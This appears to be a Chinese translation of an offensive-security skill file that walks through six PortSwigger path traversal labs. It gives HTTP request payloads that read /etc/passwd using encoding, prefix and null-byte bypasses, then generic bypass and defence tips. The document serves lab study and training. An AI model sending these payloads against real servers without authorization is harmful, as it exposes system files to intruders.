---
name: Path Traversal — Complete Deep Dive
title: 路径遍历 — 完整深度剖析
description: 完整的 PortSwigger 深度剖析，针对每一种实验环境变体提供精确的 Payload，包括零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/path-traversal/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 路径遍历 — 完整深度剖析

> **深度剖析实验手册** — 每一种 PortSwigger 实验环境变体，附精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实场景的漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准的实验环境 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：简单情形 🟢 学徒
```http
GET /image?filename=../../../etc/passwd HTTP/1.1
```
---

### 实验 2：被拦截但可通过绝对路径绕过 🟡 从业者
```http
GET /image?filename=/etc/passwd HTTP/1.1
```
遍历序列被拦截，但绝对路径可用。
---

### 实验 3：非递归剥离 🟡 从业者
```http
GET /image?filename=....//....//....//etc/passwd HTTP/1.1
```
从 `....//` 中剥离一次 `../` 后仍留下 `../`。
---

### 实验 4：剥离并配合多余的 URL 解码 🟡 从业者
```http
GET /image?filename=..%252f..%252f..%252fetc/passwd HTTP/1.1
```
双重 URL 编码：`..%252f` → 解码为 `..%2f` → 再次解码为 `../`。
---

### 实验 5：校验路径开头 🟡 从业者
```http
GET /image?filename=/var/www/images/../../../etc/passwd HTTP/1.1
```
应用校验路径是否以 `/var/www/images` 开头——那就从那里开始遍历。
---

### 实验 6：文件扩展名配合空字节 🟡 从业者
```http
GET /image?filename=../../../etc/passwd%00.png HTTP/1.1
```
空字节在 C/旧版 PHP 中会终止字符串。应用校验 `.png` 扩展名，但操作系统在 `%00` 处停止。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建可掩蔽通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞串联以提升影响
5. 尝试各种编码变体：URL、双重 URL、unicode、十六进制


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配型 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[对绕过方式的说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署稳健的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化，并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/path-traversal/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
